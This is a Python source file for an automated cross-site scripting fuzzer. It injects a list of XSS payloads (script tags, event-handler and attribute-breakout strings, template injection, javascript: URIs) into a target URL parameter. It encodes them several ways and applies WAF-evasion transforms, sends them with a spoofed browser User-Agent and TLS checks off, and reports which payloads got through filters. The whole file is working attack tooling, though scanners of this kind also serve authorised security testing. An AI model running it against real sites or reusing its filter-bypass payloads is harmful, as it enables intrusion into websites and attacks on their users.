"""
XSS payload fuzzer.

Takes a URL with an injection point parameter, tests multiple payload
variants with different encodings, checks if the payload is reflected
unfiltered in the response, and returns working payloads along with
which filters/WAFs were bypassed.
"""

from __future__ import annotations

import html
import logging
import re
import urllib.parse
from dataclasses import dataclass, field
from typing import Any

import httpx

logger = logging.getLogger("dominate.hooklet.xss_fuzzer")

try:
    from hooklet_engine.encoders.chain import EncoderChain
    _encoder_chain = EncoderChain()
    _HAS_ENCODER_CHAIN = True
except Exception:
    _HAS_ENCODER_CHAIN = False
    _encoder_chain = None


def _inline_encode(data: str, encoding: str) -> str:
    """Fallback encoder when the chain engine is unavailable."""
    import base64
    if encoding == "base64":
        return base64.b64encode(data.encode()).decode()
    if encoding == "url":
        return "".join(f"%{b:02x}" for b in data.encode())
    if encoding == "double_url":
        first = "".join(f"%{b:02x}" for b in data.encode())
        return "".join(f"%{b:02x}" for b in first.encode())
    if encoding == "html_entities":
        return "".join(f"&#{ord(c)};" for c in data)
    if encoding == "hex":
        return "".join(f"\\x{ord(c):02x}" for c in data)
    if encoding == "unicode":
        return "".join(f"\\u{ord(c):04x}" for c in data)
    if encoding == "charcode":
        codes = ",".join(str(ord(c)) for c in data)
        return f"String.fromCharCode({codes})"
    return data


def _apply_encoding(data: str, encoding: str) -> str:
    if _HAS_ENCODER_CHAIN and _encoder_chain is not None:
        if isinstance(encoding, str) and encoding in (_encoder_chain.get_all_encoders()):
            return _encoder_chain.encode_chain(data, [encoding])
    return _inline_encode(data, encoding)


_BASE_PAYLOADS = [
    {
        "name": "script_tag",
        "payload": "<script>{callback}</script>",
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "img_onerror",
        "payload": '<img src=x onerror="{callback}">',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "svg_onload",
        "payload": '<svg onload="{callback}">',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "body_onload",
        "payload": '<body onload="{callback}">',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "details_ontoggle",
        "payload": '<details open ontoggle="{callback}"><summary></summary></details>',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "input_onfocus",
        "payload": '<input onfocus="{callback}" autofocus>',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "marquee_onstart",
        "payload": '<marquee onstart="{callback}">',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "iframe_srcdoc",
        "payload": '<iframe srcdoc="<script>{callback}</script>">',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "video_onerror",
        "payload": '<video><source onerror="{callback}"></video>',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "math_xlink",
        "payload": '<math><mtext><table><mglyph><svg><mtext><textarea><path d=""><animate onbegin="{callback}">',
        "callback": "alert(1)",
        "context": "html_body",
    },
    {
        "name": "event_attr_break",
        "payload": '" onfocus="{callback}" autofocus="',
        "callback": "alert(1)",
        "context": "attribute",
    },
    {
        "name": "single_quote_attr_break",
        "payload": "' onfocus='{callback}' autofocus='",
        "callback": "alert(1)",
        "context": "attribute",
    },
    {
        "name": "script_break",
        "payload": "</script><script>{callback}</script>",
        "callback": "alert(1)",
        "context": "script_block",
    },
    {
        "name": "template_injection",
        "payload": "{{constructor.constructor('{callback}')()}}",
        "callback": "alert(1)",
        "context": "template",
    },
    {
        "name": "javascript_uri",
        "payload": "javascript:{callback}",
        "callback": "alert(1)",
        "context": "href",
    },
]

_ENCODINGS = [
    "plain",
    "url",
    "double_url",
    "html_entities",
    "hex",
    "unicode",
    "base64",
]

_WAF_EVASION_TRANSFORMS: list[tuple[str, Any]] = [
    ("case_swap", lambda p: re.sub(r"<(/?)(script|svg|img|body|iframe|details|input|video|marquee)", lambda m: f"<{m.group(1)}{m.group(2).swapcase()}", p, flags=re.I)),
    ("null_byte", lambda p: p.replace("<", "%00<")),
    ("tab_insert", lambda p: p.replace("onerror", "on\terror").replace("onload", "on\tload").replace("onfocus", "on\tfocus")),
    ("newline_insert", lambda p: p.replace("onerror", "on\nerror").replace("onload", "on\nload")),
    ("slash_insert", lambda p: p.replace("<script", "<script/")),
    ("double_angle", lambda p: p.replace("<", "<<")),
    ("backtick_quote", lambda p: p.replace('"', "`")),
    ("svg_in_math", lambda p: f"<math><mtext>{p}</mtext></math>" if "<svg" not in p else p),
]


@dataclass
class FuzzResult:
    payload_name: str
    encoding: str
    evasion: str
    sent_payload: str
    reflected: bool
    reflection_context: str
    filtered: bool
    waf_blocked: bool
    status_code: int


@dataclass
class FuzzReport:
    url: str
    parameter: str
    total_tests: int
    reflected_payloads: list[FuzzResult] = field(default_factory=list)
    blocked_payloads: list[FuzzResult] = field(default_factory=list)
    filtered_payloads: list[FuzzResult] = field(default_factory=list)


class XSSFuzzer:
    """Fuzzes a URL parameter for XSS injection points."""

    def __init__(
        self,
        timeout: float = 10.0,
        follow_redirects: bool = True,
        max_payloads: int | None = None,
    ) -> None:
        self._timeout = timeout
        self._follow_redirects = follow_redirects
        self._max_payloads = max_payloads

    async def fuzz(
        self,
        url: str,
        parameter: str,
        method: str = "GET",
        custom_headers: dict[str, str] | None = None,
    ) -> FuzzReport:
        report = FuzzReport(url=url, parameter=parameter, total_tests=0)
        headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
        if custom_headers:
            headers.update(custom_headers)

        test_cases = self._generate_test_cases()
        if self._max_payloads:
            test_cases = test_cases[:self._max_payloads]

        try:
            async with httpx.AsyncClient(
                timeout=self._timeout,
                follow_redirects=self._follow_redirects,
                verify=False,
            ) as client:
                for case in test_cases:
                    report.total_tests += 1
                    try:
                        result = await self._test_payload(
                            client, url, parameter, method, headers, case
                        )
                        if result.waf_blocked:
                            report.blocked_payloads.append(result)
                        elif result.reflected and not result.filtered:
                            report.reflected_payloads.append(result)
                        elif result.filtered:
                            report.filtered_payloads.append(result)
                    except httpx.HTTPError as e:
                        logger.debug("HTTP error testing payload %s: %s", case["name"], e)
                    except Exception as e:
                        logger.debug("Error testing payload %s: %s", case["name"], e)
        except Exception as e:
            logger.error("Fatal error during fuzzing of %s: %s", url, e)

        return report

    def _generate_test_cases(self) -> list[dict[str, str]]:
        cases: list[dict[str, str]] = []
        for base in _BASE_PAYLOADS:
            rendered = base["payload"].replace("{callback}", base["callback"])

            cases.append({
                "name": base["name"],
                "payload": rendered,
                "encoding": "plain",
                "evasion": "none",
                "context": base["context"],
            })

            for encoding in _ENCODINGS:
                if encoding == "plain":
                    continue
                try:
                    encoded = _apply_encoding(rendered, encoding)
                    cases.append({
                        "name": base["name"],
                        "payload": encoded,
                        "encoding": encoding,
                        "evasion": "none",
                        "context": base["context"],
                    })
                except Exception:
                    continue

            for evasion_name, transform_fn in _WAF_EVASION_TRANSFORMS:
                try:
                    evaded = transform_fn(rendered)
                    if evaded != rendered:
                        cases.append({
                            "name": base["name"],
                            "payload": evaded,
                            "encoding": "plain",
                            "evasion": evasion_name,
                            "context": base["context"],
                        })
                except Exception:
                    continue

        return cases

    async def _test_payload(
        self,
        client: httpx.AsyncClient,
        url: str,
        parameter: str,
        method: str,
        headers: dict[str, str],
        case: dict[str, str],
    ) -> FuzzResult:
        payload = case["payload"]

        if method.upper() == "GET":
            parsed = urllib.parse.urlparse(url)
            params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
            params[parameter] = [payload]
            new_query = urllib.parse.urlencode(params, doseq=True)
            target_url = urllib.parse.urlunparse(parsed._replace(query=new_query))
            resp = await client.get(target_url, headers=headers)
        else:
            data = {parameter: payload}
            resp = await client.post(url, data=data, headers=headers)

        body = resp.text
        status = resp.status_code

        waf_blocked = status in (403, 406, 429, 503) and len(body) < 5000

        reflected = self._check_reflection(payload, body)

        filtered = False
        if not reflected:
            filtered = self._check_filtered_reflection(payload, body)

        context = self._detect_reflection_context(payload, body) if reflected else ""

        return FuzzResult(
            payload_name=case["name"],
            encoding=case["encoding"],
            evasion=case["evasion"],
            sent_payload=payload,
            reflected=reflected,
            reflection_context=context,
            filtered=filtered,
            waf_blocked=waf_blocked,
            status_code=status,
        )

    def _check_reflection(self, payload: str, body: str) -> bool:
        if payload in body:
            return True
        if html.unescape(payload) in body:
            return True
        if urllib.parse.unquote(payload) in body:
            return True
        return False

    def _check_filtered_reflection(self, payload: str, body: str) -> bool:
        stripped = re.sub(r"</?script[^>]*>", "", payload, flags=re.I)
        stripped = re.sub(r"\bon\w+\s*=", "", stripped, flags=re.I)
        stripped = re.sub(r"javascript:", "", stripped, flags=re.I)
        if stripped and stripped in body and stripped != payload:
            return True

        canary = re.sub(r"[<>\"'=;(){}]", "", payload)
        if len(canary) > 3 and canary in body:
            return True

        return False

    def _detect_reflection_context(self, payload: str, body: str) -> str:
        idx = body.find(payload)
        if idx == -1:
            return "unknown"

        before = body[max(0, idx - 200):idx]
        after = body[idx + len(payload):idx + len(payload) + 200]

        if re.search(r"<script[^>]*>[^<]*$", before, re.I):
            return "inside_script"
        if re.search(r'=\s*["\'][^"\']*$', before):
            return "inside_attribute"
        if re.search(r"<style[^>]*>[^<]*$", before, re.I):
            return "inside_style"
        if re.search(r"<!--", before) and not re.search(r"-->", before):
            return "inside_comment"
        return "html_body"

    def to_dict(self, report: FuzzReport) -> dict[str, Any]:
        def _result_dict(r: FuzzResult) -> dict[str, Any]:
            return {
                "payload_name": r.payload_name,
                "encoding": r.encoding,
                "evasion": r.evasion,
                "sent_payload": r.sent_payload,
                "reflected": r.reflected,
                "reflection_context": r.reflection_context,
                "filtered": r.filtered,
                "waf_blocked": r.waf_blocked,
                "status_code": r.status_code,
            }

        return {
            "url": report.url,
            "parameter": report.parameter,
            "total_tests": report.total_tests,
            "reflected_count": len(report.reflected_payloads),
            "blocked_count": len(report.blocked_payloads),
            "filtered_count": len(report.filtered_payloads),
            "reflected_payloads": [_result_dict(r) for r in report.reflected_payloads],
            "blocked_payloads": [_result_dict(r) for r in report.blocked_payloads],
            "filtered_payloads": [_result_dict(r) for r in report.filtered_payloads],
        }


async def fuzz_xss(
    url: str,
    parameter: str,
    method: str = "GET",
    timeout: float = 10.0,
    max_payloads: int | None = None,
) -> dict[str, Any]:
    """Convenience function: fuzz a URL parameter for XSS."""
    fuzzer = XSSFuzzer(timeout=timeout, max_payloads=max_payloads)
    report = await fuzzer.fuzz(url, parameter, method=method)
    return fuzzer.to_dict(report)
